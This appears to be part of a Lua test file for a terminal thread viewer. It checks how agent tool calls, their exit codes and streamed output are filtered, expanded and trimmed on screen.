  local row = { id = 't_full' }
  local n = 0
  local function ev(name, data) n = n + 1; ui:event({ event = name, thread_id = row.id, seq = n, epoch = 'e', data = data or {} }) end
  for _ = 1, 4 do ev('file:write') end
  ui.histories[row.id] = { history = { seq = 50, epoch = 'e', items = {
    { index = 1, kind = 'user', text = 'first' }, { index = 2, kind = 'user', text = 'second' } } } }
  local function count(text)
    local c = 0
    for _, l in ipairs(ui:pane_lines(row)) do if l.text == text then c = c + 1 end end
    return c
  end
  eq(count('> second'), 1, 'the history is shown whole before the turn')
  ev('thread:turn_start')
  eq(count('> second'), 0, 'a full log still trims the history when a turn starts')
  eq(count('> first'), 1, '... from that turn on')
  for _ = 1, 6 do ev('turn:text', { text = 'x' }) end
  eq(count('> second'), 0, 'the cut stays when the start has left the log')
  Threads.LOG_MAX = max
end

-- BMUX-223: show all / hide successful / hide tool calls; expanding a call
-- shows its input, exit code and the output streamed while it ran
do
  local tlog = {
    { event = 'turn:text', data = { text = 'Running the tests' } },
    { event = 'tool:before', data = { name = 'read', input = { path = 'a.txt' }, invocation_id = 'i1' } },
    { event = 'tool:result', data = { name = 'read', ok = true, preview = 'hello', invocation_id = 'i1' } },
    { event = 'tool:before', data = { name = 'bash', input = { command = 'make test', timeout_sec = 60 }, invocation_id = 'i2' } },
    { event = 'tool:output', data = { name = 'bash', text = 'compiling\r\n' } },
    { event = 'tool:output', data = { name = 'bash', text = 'FAIL: one\n\27[31mred\27[0m\n' } },
    { event = 'tool:result', data = { name = 'bash', ok = true, preview = '[exit=2]\ncompiling', exit_code = 2, invocation_id = 'i2' } },
    { event = 'tool:before', data = { name = 'bash', input = { command = 'sleep 9' }, invocation_id = 'i3' } },
    { event = 'tool:output', data = { name = 'bash', text = 'still going' } },
  }
  local function text_of(lines) local t = {}; for _, l in ipairs(lines) do t[#t + 1] = l.text end; return table.concat(t, '\n') end
  local all = text_of(View.turn_lines(tlog))
  ck(all:find('tool read a.txt', 1, true) and all:find('tool bash make test', 1, true), 'show all: every call')
  ck(all:find('error [exit 2] [exit=2] compiling', 1, true), 'the result line carries the exit code; non-zero is an error: ' .. all)
  ck(all:find('tool bash sleep 9  (running)', 1, true), 'a call without a result is running')
  ck(not all:find('-- input', 1, true), 'collapsed by default')
  local ok_hidden = text_of(View.turn_lines(tlog, { filter = 'hide_ok' }))
  ck(not ok_hidden:find('tool read', 1, true), 'hide successful: a call that succeeded is left out')
  ck(ok_hidden:find('tool bash sleep 9', 1, true), 'hide successful keeps a running call')
  ck(ok_hidden:find('tool bash make test', 1, true), 'hide successful keeps a command that exited non-zero')
  ck(ok_hidden:find('Running the tests', 1, true), 'text stays')
  local none = text_of(View.turn_lines(tlog, { filter = 'hide_tools' }))
  ck(not none:find('tool ', 1, true) and none:find('Running the tests', 1, true), 'hide tool calls: none shown, text stays')
  -- the tool keys [ ] step through, and an expanded call
  local lines = View.turn_lines(tlog)
  local keys = View.tool_keys(lines)
  eq(#keys, 3, 'three tool calls to step through')
  eq(keys[2].key, 'i2', 'keys are the invocation ids')
  local ex = View.turn_lines(tlog, { expanded = { i2 = true }, selected = 'i2' })
  local et = text_of(ex)
  ck(et:find('> tool bash make test', 1, true), 'the selected call is marked')
  ck(et:find('-- input\n      command: make test\n      timeout_sec: 60', 1, true), 'expanded: the input, every field: ' .. et)
  ck(et:find('-- exit code 2', 1, true), 'expanded: the exit code')
  ck(et:find('-- output\n      compiling\n      FAIL: one\n      ?[31mred?[0m', 1, true), 'expanded: the streamed output, control bytes stripped: ' .. et)
  for _, l in ipairs(ex) do ck(not l.text:find('[%z\1-\31]'), 'no control bytes reach the canvas') end
  local ex3 = text_of(View.turn_lines(tlog, { expanded = { i3 = true } }))
  ck(ex3:find('-- output\n      still going', 1, true), 'a running call shows its output so far')
  -- two calls at once: output goes to the call it names (BMUX-306), and
  -- output naming a call this log does not hold goes to none
  local two = {
    { event = 'tool:before', data = { name = 'bash', input = { command = 'a' }, invocation_id = 'p1' } },
    { event = 'tool:before', data = { name = 'bash', input = { command = 'b' }, invocation_id = 'p2' } },
    { event = 'tool:output', data = { name = 'bash', text = 'from-a', invocation_id = 'p1' } },
    { event = 'tool:output', data = { name = 'bash', text = 'from-b', invocation_id = 'p2' } },
    { event = 'tool:output', data = { name = 'bash', text = 'from-nobody', invocation_id = 'p9' } },
  }
  local first = text_of(View.turn_lines(two, { expanded = { p1 = true } }))
  ck(first:find('from-a', 1, true) and not first:find('from-b', 1, true), 'output lands on the call it names: ' .. first)
  local second = text_of(View.turn_lines(two, { expanded = { p2 = true } }))
  ck(second:find('from-b', 1, true) and not second:find('from-a', 1, true) and not second:find('from-nobody', 1, true),
    'and only there: ' .. second)
  -- a long output keeps its tail
  local long = { { event = 'tool:before', data = { name = 'bash', input = { command = 'seq' }, invocation_id = 'x' } } }
  local buf = {}
  for i = 1, 300 do buf[#buf + 1] = 'line ' .. i end
  long[2] = { event = 'tool:output', data = { text = table.concat(buf, '\n') } }
  local lt = text_of(View.turn_lines(long, { expanded = { x = true } }))
  ck(lt:find('(100 earlier lines not shown)', 1, true) and lt:find('line 300', 1, true) and not lt:find('line 100\n', 1, true),
    'a long output shows its last ' .. View.EXPAND_LINES .. ' lines')
  -- the stored transcript follows the same filter
  local hist = { items = { { kind = 'user', text = 'go' }, { kind = 'tool', name = 'read', input = { path = 'x' } },
    { kind = 'tool_result', ok = true, preview = 'data' }, { kind = 'tool', name = 'bash', input = { command = 'false' } },
    { kind = 'tool_result', ok = false, preview = '[exit=1]' } } }
  local hh = text_of(View.history_lines(hist, nil, { filter = 'hide_ok' }))
  ck(not hh:find('tool read', 1, true) and hh:find('tool bash false', 1, true), 'history: hide successful')
  local he = text_of(View.history_lines(hist, nil, { expanded = { h2 = true } }))
  ck(he:find('-- exit code 1', 1, true) and he:find('command: false', 1, true), 'history: an expanded stored call')
end

if fails > 0 then io.write('bmux_threadview: ', fails, ' failure(s)\n'); os.exit(1) end
io.write('bmux_threadview: ok\n')
